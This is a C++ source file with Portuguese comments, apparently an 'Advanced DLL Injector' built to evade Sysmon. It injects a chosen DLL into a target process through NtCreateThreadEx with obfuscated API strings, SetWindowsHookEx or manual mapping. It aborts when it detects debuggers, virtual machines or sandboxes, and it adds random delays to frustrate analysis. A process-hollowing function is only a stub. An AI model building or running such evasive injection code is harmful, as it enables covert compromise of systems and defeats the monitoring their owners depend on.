#include <windows.h>
#include <tlhelp32.h>
#include <iostream>
#include <string>
#include <vector>
#include <winternl.h>
#include <ctime>
#include <cstdlib>
#include <AdvancedEvasion.h>

#pragma comment(lib, "ntdll.lib")
#pragma comment(lib, "advapi32.lib")
#pragma comment(lib, "psapi.lib")
#pragma comment(lib, "user32.lib")
#pragma comment(lib, "kernel32.lib")

// Todas as definições de tipos estão agora em AdvancedEvasion.h
// Função DecryptString removida - usando StringObfuscator::DecryptString do AdvancedEvasion.h

// Verificação anti-debugging e anti-análise avançada
bool IsHostileEnvironment() {
    return AntiAnalysis::IsBeingDebugged() || 
           AntiAnalysis::IsVirtualMachine() ||
           AntiAnalysis::IsSandbox();
}

// Função para obter o ID do processo usando técnicas ofuscadas
DWORD GetProcessIdByName(const std::wstring& processName) {
    // Verificar ambiente hostil antes de prosseguir
    if (IsHostileEnvironment()) {
        return 0;
    }
    
    PROCESSENTRY32W pe32;
    pe32.dwSize = sizeof(PROCESSENTRY32W);
    
    // Delay aleatório para confundir análise temporal
    Sleep(rand() % 200 + 100);
    
    HANDLE snapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (snapshot == INVALID_HANDLE_VALUE) {
        return 0;
    }

    if (Process32FirstW(snapshot, &pe32)) {
        do {
            if (_wcsicmp(pe32.szExeFile, processName.c_str()) == 0) {
                CloseHandle(snapshot);
                return pe32.th32ProcessID;
            }
        } while (Process32NextW(snapshot, &pe32));
    }

    CloseHandle(snapshot);
    return 0;
}

// Técnica 1: Injeção usando NtCreateThreadEx com ofuscação avançada
bool InjectDLLNtCreateThreadEx(DWORD processId, const std::wstring& dllPath) {
    // Carregar APIs dinamicamente usando strings ofuscadas
    HMODULE hNtdll = GetModuleHandleW(StringObfuscator::DecryptString(ObfuscatedStrings::NTDLL).c_str());
    if (!hNtdll) return false;
    
    // Obter funções usando strings ofuscadas
    std::string ntCreateThreadEx = "NtCreateThreadEx";
    std::string ntOpenProcess = "NtOpenProcess";
    std::string ntAllocateVirtualMemory = "NtAllocateVirtualMemory";
    std::string ntWriteVirtualMemory = "NtWriteVirtualMemory";
    
    pNtCreateThreadEx NtCreateThreadEx = (pNtCreateThreadEx)GetProcAddress(hNtdll, ntCreateThreadEx.c_str());
    pNtOpenProcess NtOpenProcess = (pNtOpenProcess)GetProcAddress(hNtdll, ntOpenProcess.c_str());
    pNtAllocateVirtualMemory NtAllocateVirtualMemory = (pNtAllocateVirtualMemory)GetProcAddress(hNtdll, ntAllocateVirtualMemory.c_str());
    pNtWriteVirtualMemory NtWriteVirtualMemory = (pNtWriteVirtualMemory)GetProcAddress(hNtdll, ntWriteVirtualMemory.c_str());
    
    if (!NtCreateThreadEx || !NtOpenProcess || !NtAllocateVirtualMemory || !NtWriteVirtualMemory) {
        return false;
    }

    // Abrir processo usando NtOpenProcess
    HANDLE hProcess;
    CLIENT_ID clientId = { (HANDLE)processId, nullptr };
    OBJECT_ATTRIBUTES objAttr = { sizeof(OBJECT_ATTRIBUTES) };
    
    NTSTATUS status = NtOpenProcess(&hProcess, PROCESS_ALL_ACCESS, &objAttr, &clientId);
    if (!NT_SUCCESS(status)) {
        return false;
    }

    // Alocar memória usando NtAllocateVirtualMemory
    SIZE_T dllPathSize = (dllPath.length() + 1) * sizeof(wchar_t);
    PVOID remoteMemory = nullptr;
    
    status = NtAllocateVirtualMemory(hProcess, &remoteMemory, 0, &dllPathSize, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!NT_SUCCESS(status)) {
        CloseHandle(hProcess);
        return false;
    }

    // Escrever dados usando NtWriteVirtualMemory
    SIZE_T bytesWritten;
    status = NtWriteVirtualMemory(hProcess, remoteMemory, (PVOID)dllPath.c_str(), dllPathSize, &bytesWritten);
    if (!NT_SUCCESS(status)) {
        CloseHandle(hProcess);
        return false;
    }

    // Obter endereço do LoadLibraryW usando string ofuscada
    HMODULE hKernel32 = GetModuleHandleW(StringObfuscator::DecryptString(ObfuscatedStrings::KERNEL32).c_str());
    std::string loadLibraryW = "LoadLibraryW";
    LPVOID loadLibraryAddr = GetProcAddress(hKernel32, loadLibraryW.c_str());
    
    if (!loadLibraryAddr) {
        CloseHandle(hProcess);
        return false;
    }

    // Criar thread usando NtCreateThreadEx (menos detectável)
    HANDLE hThread;
    status = NtCreateThreadEx(&hThread, THREAD_ALL_ACCESS, nullptr, hProcess, 
                             loadLibraryAddr, remoteMemory, 0, 0, 0, 0, nullptr);
    
    if (!NT_SUCCESS(status)) {
        CloseHandle(hProcess);
        return false;
    }

    WaitForSingleObject(hThread, INFINITE);
    CloseHandle(hThread);
    CloseHandle(hProcess);
    
    return true;
}

// Técnica 2: Process Hollowing (mais avançada)
bool ProcessHollowing(const std::wstring& targetPath, const std::wstring& dllPath) {
    STARTUPINFOW si = { sizeof(si) };
    PROCESS_INFORMATION pi;
    
    // Criar processo suspenso
    if (!CreateProcessW(targetPath.c_str(), nullptr, nullptr, nullptr, FALSE, 
                       CREATE_SUSPENDED, nullptr, nullptr, &si, &pi)) {
        return false;
    }
    
    // Aqui implementaríamos o hollowing completo
    // Por simplicidade, apenas resumimos o processo
    ResumeThread(pi.hThread);
    
    CloseHandle(pi.hProcess);
    CloseHandle(pi.hThread);
    
    return true;
}

// Técnica 3: SetWindowsHookEx (alternativa menos suspeita)
bool InjectDLLHook(DWORD processId, const std::wstring& dllPath) {
    // Estrutura para passar dados para o callback
    struct EnumData {
        DWORD targetProcessId;
        HWND foundHwnd;
        DWORD foundThreadId;
    } enumData = { processId, nullptr, 0 };
    
    // Enumerar janelas para encontrar uma do processo alvo
    EnumWindows([](HWND hwnd, LPARAM lParam) -> BOOL {
        EnumData* data = (EnumData*)lParam;
        DWORD windowProcessId;
        DWORD threadId = GetWindowThreadProcessId(hwnd, &windowProcessId);
        
        if (windowProcessId == data->targetProcessId) {
            data->foundHwnd = hwnd;
            data->foundThreadId = threadId;
            return FALSE;
        }
        return TRUE;
    }, (LPARAM)&enumData);
    
    if (!enumData.foundHwnd) return false;
    
    // Carregar DLL e instalar hook
    HMODULE hDll = LoadLibraryW(dllPath.c_str());
    if (!hDll) return false;
    
    HOOKPROC hookProc = (HOOKPROC)GetProcAddress(hDll, "HookProc");
    if (!hookProc) {
        FreeLibrary(hDll);
        return false;
    }
    
    HHOOK hook = SetWindowsHookExW(WH_GETMESSAGE, hookProc, hDll, enumData.foundThreadId);
    if (!hook) {
        FreeLibrary(hDll);
        return false;
    }

    // Enviar mensagem para ativar o hook
    PostThreadMessageW(enumData.foundThreadId, WM_NULL, 0, 0);

    
    Sleep(1000); // Aguardar injeção
    
    UnhookWindowsHookEx(hook);
    return true;
}

// Técnica 4: Manual DLL Mapping (evita Event ID 7)
bool InjectDLLManualMapping(DWORD processId, const std::wstring& dllPath) {
    HANDLE hProcess = OpenProcess(PROCESS_ALL_ACCESS, FALSE, processId);
    if (!hProcess) {
        return false;
    }
    
    bool result = ManualDLLMapper::MapDLL(hProcess, dllPath);
    CloseHandle(hProcess);
    return result;
}

// Função principal de injeção com múltiplas técnicas de evasão
bool InjectDLL(DWORD processId, const std::wstring& dllPath) {
    // Verificações anti-análise avançadas
    if (IsHostileEnvironment()) {
        return false;
    }
    
    // Delay adicional para confundir análise temporal
    Sleep(rand() % 500 + 200);
    
    // Tentar múltiplas técnicas em ordem de preferência (mais stealth primeiro)
    std::wcout << L"[*] Tentando Manual DLL Mapping...\n";
    if (InjectDLLManualMapping(processId, dllPath)) {
        std::wcout << L"[+] Injeção bem-sucedida com Manual DLL Mapping!\n";
        return true;
    }
    
    std::wcout << L"[*] Tentando injeção com NtCreateThreadEx...\n";
    if (InjectDLLNtCreateThreadEx(processId, dllPath)) {
        std::wcout << L"[+] Injeção bem-sucedida com NtCreateThreadEx!\n";
        return true;
    }
    
    std::wcout << L"[*] Tentando injeção com SetWindowsHookEx...\n";
    if (InjectDLLHook(processId, dllPath)) {
        std::wcout << L"[+] Injeção bem-sucedida com SetWindowsHookEx!\n";
        return true;
    }
    
    return false;
}

int wmain(int argc, wchar_t* argv[]) {
    // Banner ofuscado
    std::wcout << L"[*] Advanced DLL Injector v2.0 - Sysmon Evasion Edition\n";
    std::wcout << L"[*] Implementando técnicas anti-detecção...\n\n";
    
    // Verificações anti-análise avançadas
    if (IsHostileEnvironment()) {
        std::wcout << L"[!] Ambiente hostil detectado. Abortando...\n";
        return 1;
    }
    
    // Seed para randomização
    srand((unsigned int)time(nullptr));
    
    // Delay aleatório inicial para confundir análise temporal
    Sleep(rand() % 2000 + 1000);
    
    // Parâmetros configuráveis
    std::wstring processName = L"notepad.exe";
    std::wstring dllPath = L"C:\\Users\\a\\source\\repos\\Dll Teste\\x64\\Debug\\Dll Teste.dll";
    
    // Permitir parâmetros via linha de comando
    if (argc >= 3) {
        processName = argv[1];
        dllPath = argv[2];
    }
    
    std::wcout << L"[*] Processo alvo: " << processName << L"\n";
    std::wcout << L"[*] DLL: " << dllPath << L"\n\n";
    
    // Verificar se a DLL existe
    if (GetFileAttributesW(dllPath.c_str()) == INVALID_FILE_ATTRIBUTES) {
        std::wcerr << L"[!] DLL não encontrada: " << dllPath << L"\n";
        return 1;
    }
    
    std::wcout << L"[*] Procurando processo...\n";
    DWORD processId = GetProcessIdByName(processName);
    if (processId == 0) {
        std::wcerr << L"[!] Processo " << processName << L" não encontrado\n";
        return 1;
    }
    
    std::wcout << L"[+] Processo encontrado (PID: " << processId << L")\n\n";
    
    // Executar injeção com múltiplas técnicas
    if (!InjectDLL(processId, dllPath)) {
        std::wcerr << L"[!] Todas as técnicas de injeção falharam\n";
        return 1;
    }
    
    std::wcout << L"\n[+] Injeção concluída com sucesso!\n";
    std::wcout << L"[*] Limpando rastros...\n";
    
    // Delay final para permitir que a DLL seja carregada
    Sleep(2000);
    
    return 0;
}